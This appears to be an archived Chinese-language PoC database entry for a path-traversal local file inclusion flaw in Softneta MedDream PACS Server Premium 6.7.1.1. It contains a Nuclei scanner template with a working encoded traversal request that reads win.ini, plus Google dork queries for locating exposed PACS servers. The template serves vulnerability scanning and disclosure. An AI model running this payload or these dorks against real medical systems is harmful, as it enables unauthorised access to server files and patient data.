---
title: 'sofneta-mecdream-pacs-lfi: Softneta MedDream PACS Server Premium 6.7.1.1 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: softneta
product: Softneta MedDream PACS Server Premium
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sofneta-mecdream-pacs-lfi.yaml
biupoc_url: https://poc.biu.life/ti/mU5EpM9TAvqreBSl79MidblKKAdLJcD5nEQmNLfDzkbV4u62Dmscl4S-re2pqj2Pmcb0WlZpUC0q889NShj7OeK8LuqBEbzFcRtaNnI6vi33S60wzbQySckM1J_kZAYMstFfq3wdAoRtVSITkTFs
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sofneta-mecdream-pacs-lfi.yaml
- https://s4e.io/tools/softneta-meddream-pacs-server-local-file-inclusion
- https://digital.nhs.uk/cyber-alerts/2023/cc-4373
- https://www.exploit-db.com/
- https://meddream.com/products/meddream-pacs-server/
---

# sofneta-mecdream-pacs-lfi: Softneta MedDream PACS Server Premium 6.7.1.1 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mU5EpM9TAvqreBSl79MidblKKAdLJcD5nEQmNLfDzkbV4u62Dmscl4S-re2pqj2Pmcb0WlZpUC0q889NShj7OeK8LuqBEbzFcRtaNnI6vi33S60wzbQySckM1J_kZAYMstFfq3wdAoRtVSITkTFs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Softneta MedDream PACS Server Premium
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Softneta MedDream PACS Server Premium 6.7.1.1 is vulnerable to local file inclusion.

## PoC

```yaml
id: sofneta-mecdream-pacs-lfi

info:
  name: Softneta MedDream PACS Server Premium 6.7.1.1 - Local File Inclusion
  author: 0x_akoko
  severity: high
  description: Softneta MedDream PACS Server Premium 6.7.1.1 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/45347
    - https://www.softneta.com/products/meddream-pacs-server/downloads.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
    cpe: cpe:2.3:a:softneta:meddream_pacs:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    google-query: inurl:pacs/login.php, inurl:pacsone/login.php, inurl:pacsone filetype:php home, inurl:pacsone filetype:php login
    product: meddream_pacs
    vendor: softneta
  tags: sofneta,lfi,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/pacs/nocache.php?path=%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5cWindows%5cwin.ini"

    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and
# digest: 490a00463044022062bf9a870e0c23a43e6f9b9f197f696ece3a6bcc3ec67e501ae8f27c250a58cb02203478643a1073903fac1e6c45c0977bbf1da0864911137ecddea1301481cc0c08:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sofneta-mecdream-pacs-lfi-softneta-meddream-pacs-server-premium-6-7-1-1-local-file-inclusi.yaml`](../../pocs/2025/2025_sofneta-mecdream-pacs-lfi-softneta-meddream-pacs-server-premium-6-7-1-1-local-file-inclusi.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sofneta-mecdream-pacs-lfi.yaml
- https://s4e.io/tools/softneta-meddream-pacs-server-local-file-inclusion
- https://digital.nhs.uk/cyber-alerts/2023/cc-4373
- https://www.exploit-db.com/
- https://meddream.com/products/meddream-pacs-server/
